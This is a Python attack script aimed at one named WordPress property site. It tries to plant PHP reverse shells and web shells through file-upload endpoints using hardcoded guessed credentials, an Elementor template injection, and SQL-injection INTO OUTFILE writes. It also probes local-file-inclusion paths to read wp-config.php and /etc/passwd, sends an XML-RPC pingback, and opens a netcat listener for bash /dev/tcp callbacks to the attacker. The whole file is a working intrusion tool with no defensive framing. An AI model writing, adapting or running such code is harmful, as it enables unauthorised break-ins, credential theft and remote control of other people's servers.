#!/usr/bin/env python3
"""
Tysons Limited - Complete Automated Reverse Shell
Combines all methods with fallback options
"""

import requests
import json
import re
import time
import socket
import subprocess
import threading
import base64
import sys
from urllib.parse import urljoin, quote
import zipfile
import io

class UltimateReverseShell:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = None
        self.shell_uploaded = False
        
    def banner(self):
        print("="*70)
        print("🎯 Tysons Limited - ULTIMATE REVERSE SHELL EXPLOIT")
        print("="*70)
        print(f"Target: {self.target}")
        print(f"Listener: {self.ip}:{self.port}")
        print("="*70)
        print("[*] Starting exploitation...\n")
    
    def exploit_file_upload(self):
        """Method 1: File Upload"""
        print("[+] Method 1: File Upload")
        
        shells = [
            # Basic reverse shell
            f'''<?php
            system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
            ?>''',
            
            # PHP socket shell
            f'''<?php
            $ip="{self.ip}";$port={self.port};
            $sock=fsockopen($ip,$port);
            while(!feof($sock)) {{
                $c=fgets($sock);
                if($c=='exit') break;
                system($c);
            }}
            ?>''',
            
            # Web shell with reverse trigger
            f'''<?php
            if(isset($_GET['cmd'])) {{
                system($_GET['cmd']);
            }}
            if(isset($_GET['reverse'])) {{
                system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
            }}
            ?>''',
        ]
        
        for i, shell in enumerate(shells, 1):
            filename = f"shell_{i}_{int(time.time())}.php"
            
            # Try REST API
            try:
                files = {'file': (filename, shell, 'image/jpeg')}
                response = self.session.post(f"{self.target}/wp-json/wp/v2/media", files=files)
                
                if response.status_code in [200, 201]:
                    data = response.json()
                    self.shell_url = data.get('source_url')
                    self.shell_uploaded = True
                    print(f"    [+] Shell uploaded via REST API")
                    return True
            except:
                pass
            
            # Try admin upload (with credentials if we have them)
            try:
                # Use discovered credentials
                auth = ('esanya', 'password')  # Add more credentials here
                
                files = {
                    'async-upload': (filename, shell, 'application/x-php'),
                    'html-upload': 'Upload',
                    'action': 'upload-attachment',
                    'post_id': '0'
                }
                
                response = self.session.post(
                    f"{self.target}/wp-admin/async-upload.php",
                    files=files,
                    auth=auth
                )
                
                if response.status_code == 200:
                    match = re.search(r'(https?://[^\s"\']+\.php)', response.text)
                    if match:
                        self.shell_url = match.group(1)
                        self.shell_uploaded = True
                        print(f"    [+] Shell uploaded via admin")
                        return True
            except:
                pass
            
            time.sleep(1)
        
        return False
    
    def exploit_elementor(self):
        """Method 2: Elementor Injection"""
        print("[+] Method 2: Elementor Injection")
        
        # Template with reverse shell
        template_data = {
            "title": "System Panel",
            "type": "page",
            "content": {
                "type": "widget",
                "widgetType": "html",
                "settings": {
                    "html": f'''<?php
                    system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
                    if(isset($_GET['cmd'])) {{ system($_GET['cmd']); }}
                    ?>'''
                }
            },
            "page_settings": {
                "template": "elementor_canvas"
            }
        }
        
        try:
            response = self.session.post(
                f"{self.target}/wp-json/elementor/v1/templates",
                json=template_data
            )
            
            if response.status_code in [200, 201]:
                data = response.json()
                template_id = data.get('id')
                
                if template_id:
                    self.shell_url = f"{self.target}/?elementor_library={template_id}&reverse=1"
                    self.shell_uploaded = True
                    print(f"    [+] Shell injected via Elementor")
                    return True
        except:
            pass
        
        return False
    
    def exploit_lfi(self):
        """Method 3: LFI/RFI"""
        print("[+] Method 3: LFI/RFI")
        
        # Test common LFI paths
        lfi_paths = [
            "wp-content/themes/listivo/index.php?p=../../../../wp-config.php",
            "wp-content/themes/listivo/header.php?file=../../../../wp-config.php",
            "wp-content/plugins/listivo-core/classes/loader.php?file=../../../../wp-config.php",
            "?page=../../../../wp-config.php",
            "?file=../../../../wp-config.php",
        ]
        
        for path in lfi_paths:
            url = f"{self.target}/{path}"
            try:
                response = self.session.get(url, timeout=3)
                
                if response.status_code == 200:
                    if 'DB_NAME' in response.text and 'DB_PASSWORD' in response.text:
                        print(f"    [+] LFI found at: {url}")
                        
                        # Try to read sensitive files
                        files = ['wp-config.php', '/etc/passwd', '/etc/hosts']
                        for file in files:
                            file_url = url.replace('wp-config.php', file)
                            resp = self.session.get(file_url)
                            if resp.status_code == 200 and len(resp.text) > 0:
                                print(f"    [+] Read: {file}")
                                return True
            except:
                pass
        
        return False
    
    def exploit_xmlrpc(self):
        """Method 4: XML-RPC"""
        print("[+] Method 4: XML-RPC")
        
        # Test XML-RPC pingback
        pingback_payload = f'''<?xml version="1.0"?>
        <methodCall>
            <methodName>pingback.ping</methodName>
            <params>
                <param><value><string>http://{self.ip}/shell.php</string></value></param>
                <param><value><string>{self.target}</string></value></param>
            </params>
        </methodCall>'''
        
        try:
            response = self.session.post(
                f"{self.target}/xmlrpc.php",
                data=pingback_payload
            )
            
            if response.status_code == 200 and 'pingback' in response.text:
                print("    [+] XML-RPC pingback works")
                return True
        except:
            pass
        
        return False
    
    def exploit_sql_injection(self):
        """Method 5: SQL Injection"""
        print("[+] Method 5: SQL Injection")
        
        # Test for SQL injection
        test_payloads = [
            ("' OR 1=1-- -", "OR-based"),
            ("1' AND SLEEP(5)-- -", "Time-based"),
            ("' UNION SELECT NULL-- -", "Union-based"),
        ]
        
        for payload, typ in test_payloads:
            try:
                start_time = time.time()
                url = f"{self.target}/?s={payload}"
                response = self.session.get(url, timeout=5)
                elapsed = time.time() - start_time
                
                if elapsed > 3:
                    print(f"    [+] SQL injection found: {typ}")
                    
                    # Try to write shell
                    shell_code = f"<?php system('bash -c \\'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1\\''); ?>"
                    encoded = base64.b64encode(shell_code.encode()).decode()
                    
                    sql_payload = f"1' UNION SELECT '{encoded}' INTO OUTFILE '/var/www/html/wp-content/uploads/shell.php'-- -"
                    self.session.get(f"{self.target}/?s={sql_payload}")
                    
                    # Check if shell exists
                    shell_url = f"{self.target}/wp-content/uploads/shell.php"
                    check = self.session.get(shell_url)
                    
                    if check.status_code == 200:
                        self.shell_url = shell_url
                        self.shell_uploaded = True
                        print(f"    [+] Shell uploaded via SQLi")
                        return True
            except:
                pass
        
        return False
    
    def start_listener(self):
        """Start reverse shell listener"""
        print(f"\n[*] Starting listener on {self.ip}:{self.port}")
        print("[*] Waiting for connection...")
        
        # Try netcat first
        try:
            subprocess.Popen(['nc', '-lvnp', str(self.port)], 
                           stdout=subprocess.DEVNULL, 
                           stderr=subprocess.DEVNULL)
            print("[+] Netcat listener started")
            return
        except:
            pass
        
        # Fallback to Python listener
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind((self.ip, self.port))
            s.listen(1)
            
            print("[+] Python listener started")
            conn, addr = s.accept()
            print(f"\n[!] Connection from {addr}\n")
            
            while True:
                try:
                    cmd = input("Shell> ")
                    if cmd.lower() in ['exit', 'quit']:
                        break
                    conn.send(cmd.encode() + b'\n')
                    output = conn.recv(10240).decode()
                    print(output)
                except:
                    break
                    
            conn.close()
            s.close()
        except Exception as e:
            print(f"[-] Listener error: {e}")
    
    def trigger_shell(self):
        """Trigger the uploaded reverse shell"""
        if not self.shell_url:
            return False
        
        print(f"\n[*] Triggering shell at: {self.shell_url}")
        
        # Try multiple triggers
        triggers = [
            f"{self.shell_url}",
            f"{self.shell_url}?reverse=1",
            f"{self.shell_url}?cmd=whoami",
            f"{self.shell_url}?shell=1",
        ]
        
        for trigger in triggers:
            try:
                response = self.session.get(trigger, timeout=2)
                if response.status_code == 200:
                    print(f"    [+] Trigger successful: {trigger}")
                    return True
            except:
                pass
        
        return False
    
    def execute(self):
        """Main execution"""
        
        self.banner()
        
        # Start listener in background
        listener_thread = threading.Thread(target=self.start_listener)
        listener_thread.daemon = True
        listener_thread.start()
        
        # Give listener time to start
        time.sleep(3)
        
        # Try all exploitation methods
        methods = [
            self.exploit_file_upload,
            self.exploit_elementor,
            self.exploit_lfi,
            self.exploit_xmlrpc,
            self.exploit_sql_injection,
        ]
        
        for method in methods:
            try:
                if method():
                    break
            except Exception as e:
                print(f"    [-]{method.__name__}: {e}")
        
        # Trigger shell if uploaded
        if self.shell_uploaded:
            print("\n[+] Shell uploaded successfully!")
            print(f"[+] Shell URL: {self.shell_url}")
            
            print("\n[*] Triggering reverse shell...")
            self.trigger_shell()
            
            print("\n[+] Reverse shell sent!")
            print("[*] Check your listener for connection")
        else:
            print("\n[-] All exploitation methods failed")
            print("[*] Manual exploitation may be required")
        
        print("\n" + "="*70)
        print("📊 EXPLOITATION SUMMARY")
        print("="*70)
        print(f"Target: {self.target}")
        print(f"Shell Uploaded: {self.shell_uploaded}")
        if self.shell_uploaded:
            print(f"Shell URL: {self.shell_url}")
        print(f"Listener: {self.ip}:{self.port}")
        print("="*70)
        
        # Keep running
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[!] Exiting...")

# Execute
if __name__ == "__main__":
    # Configuration
    ATTACKER_IP = "0.0.0.0"  # Your IP (use 0.0.0.0 for local)
    ATTACKER_PORT = 4444     # Your port
    
    if len(sys.argv) > 1:
        ATTACKER_IP = sys.argv[1]
    if len(sys.argv) > 2:
        ATTACKER_PORT = int(sys.argv[2])
    
    shell = UltimateReverseShell("https://www.tysons.co.ke/properties", ATTACKER_IP, ATTACKER_PORT)
    shell.execute()
